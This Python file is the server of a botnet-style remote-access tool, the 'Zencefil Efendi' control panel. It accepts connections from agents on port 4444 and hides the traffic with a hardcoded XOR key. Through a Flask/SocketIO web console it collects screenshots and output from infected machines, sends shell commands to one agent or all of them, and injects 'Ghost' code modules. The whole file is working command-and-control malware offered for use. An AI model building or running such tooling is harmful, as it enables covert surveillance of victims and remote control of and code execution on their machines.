#!/usr/bin/env python3
import eventlet
eventlet.monkey_patch()

from flask import Flask, render_template, request
from flask_socketio import SocketIO, emit
import threading
import sys
import os
import base64
import socket

# ZENCEFIL EFENDI - NEURO CONTROL INTERFACE

app = Flask(__name__)
app.config['SECRET_KEY'] = 'zencefil_secret!'
socketio = SocketIO(app, cors_allowed_origins='*', logger=False, engineio_logger=False)

TCP_IP = '0.0.0.0'
TCP_PORT = 4444
WEB_PORT = 5000
KEY = b'ZencefilEfendiSecretKey'
active_agents = {}

def xor_cipher(data, key):
    output = bytearray(len(data))
    for i in range(len(data)):
        output[i] = data[i] ^ key[i % len(key)]
    return bytes(output)

class AgentHandler(threading.Thread):
    def __init__(self, conn, addr):
        threading.Thread.__init__(self)
        self.conn = conn
        self.addr = addr
        self.ip = addr[0]
        self.running = True
        
    def run(self):
        print(f"[+] Agent connected: {self.ip}")
        socketio.emit('agent_connected', {'ip': self.ip, 'id': self.ip.replace('.', '_')})
        
        while self.running:
            try:
                data = self.conn.recv(4096 * 4)
                if not data: break
                decoded = xor_cipher(data, KEY)
                try:
                    text_data = decoded.decode()
                    if text_data.startswith("SCREENSHOT:"):
                        _, img_data = text_data.split(":", 1)
                        socketio.emit('agent_screenshot', {'ip': self.ip, 'data': img_data})
                    else:
                        socketio.emit('agent_output', {'ip': self.ip, 'data': text_data})
                except:
                    pass
            except Exception as e:
                print(f"[-] Agent Error {self.ip}: {e}")
                break
        
        print(f"[-] Agent disconnected: {self.ip}")
        socketio.emit('agent_disconnected', {'ip': self.ip, 'id': self.ip.replace('.', '_')})
        self.conn.close()
        if self.ip in active_agents:
            del active_agents[self.ip]

    def send_command(self, cmd):
        try:
            if isinstance(cmd, str): cmd = cmd.encode()
            encrypted = xor_cipher(cmd, KEY)
            self.conn.send(encrypted)
        except:
            pass

def tcp_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((TCP_IP, TCP_PORT))
    s.listen(5)
    print(f"[*] TCP Listener started on {TCP_PORT}")
    while True:
        conn, addr = s.accept()
        handler = AgentHandler(conn, addr)
        active_agents[addr[0]] = handler
        handler.start()

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/favicon.ico')
def favicon():
    return "", 204

@socketio.on('connect')
def test_connect():
    emit('server_log', {'data': 'Connected to Zencefil Neuro-Control'})

@socketio.on('send_command')
def handle_command(json):
    target = json.get('target_ip')
    cmd = json.get('command')
    
    if target in active_agents:
        final_cmd = cmd
        if cmd.startswith('ghost '):
            try:
                _, filename = cmd.split(' ', 1)
                if os.path.exists(filename):
                    with open(filename, 'r') as f:
                        code_data = f.read()
                    final_cmd = f"GHOST:{len(code_data)}:{code_data}"
                    emit('server_log', {'data': f"Injecting Ghost Module: {filename} ({len(code_data)} bytes)"})
                else:
                    emit('server_log', {'data': f"Error: Module {filename} not found on server."})
                    return
            except Exception as e:
                emit('server_log', {'data': f"Ghost Error: {e}"})
                return

        active_agents[target].send_command(final_cmd)
        if not cmd.startswith('ghost '):
            emit('server_log', {'data': f"Sent to {target}: {cmd}"})
    else:
        emit('server_log', {'data': f"Target {target} not found"})

@socketio.on('broadcast_command')
def broadcast(json):
    cmd = json.get('command')
    for ip, agent in active_agents.items():
        agent.send_command(cmd)
    emit('server_log', {'data': f"Broadcasted: {cmd}"})

# --- MOCK/DEMO EVENT HANDLERS ---
@socketio.on('mock_agent_connect')
def mock_connect(data):
    socketio.emit('agent_connected', {'ip': data['ip'], 'id': data['id']})

@socketio.on('mock_agent_output')
def mock_output(data):
    socketio.emit('agent_output', {'ip': data['ip'], 'data': data['data']})

@socketio.on('mock_screenshot')
def mock_screenshot(data):
    socketio.emit('agent_screenshot', {'ip': data['ip'], 'data': data['data']})

@socketio.on('mock_server_log')
def mock_log(data):
    socketio.emit('server_log', {'data': data['data']})

if __name__ == '__main__':
    t = threading.Thread(target=tcp_server)
    t.daemon = True
    t.start()
    
    app.config['TEMPLATES_AUTO_RELOAD'] = True
    app.config['SEND_FILE_MAX_AGE_DEFAULT'] = 0
    
    print(f"[*] Web Server starting on port {WEB_PORT}...")
    print(f"[*] TCP Listener on port {TCP_PORT}")
    socketio.run(app, host='0.0.0.0', port=WEB_PORT, debug=True, use_reloader=False)
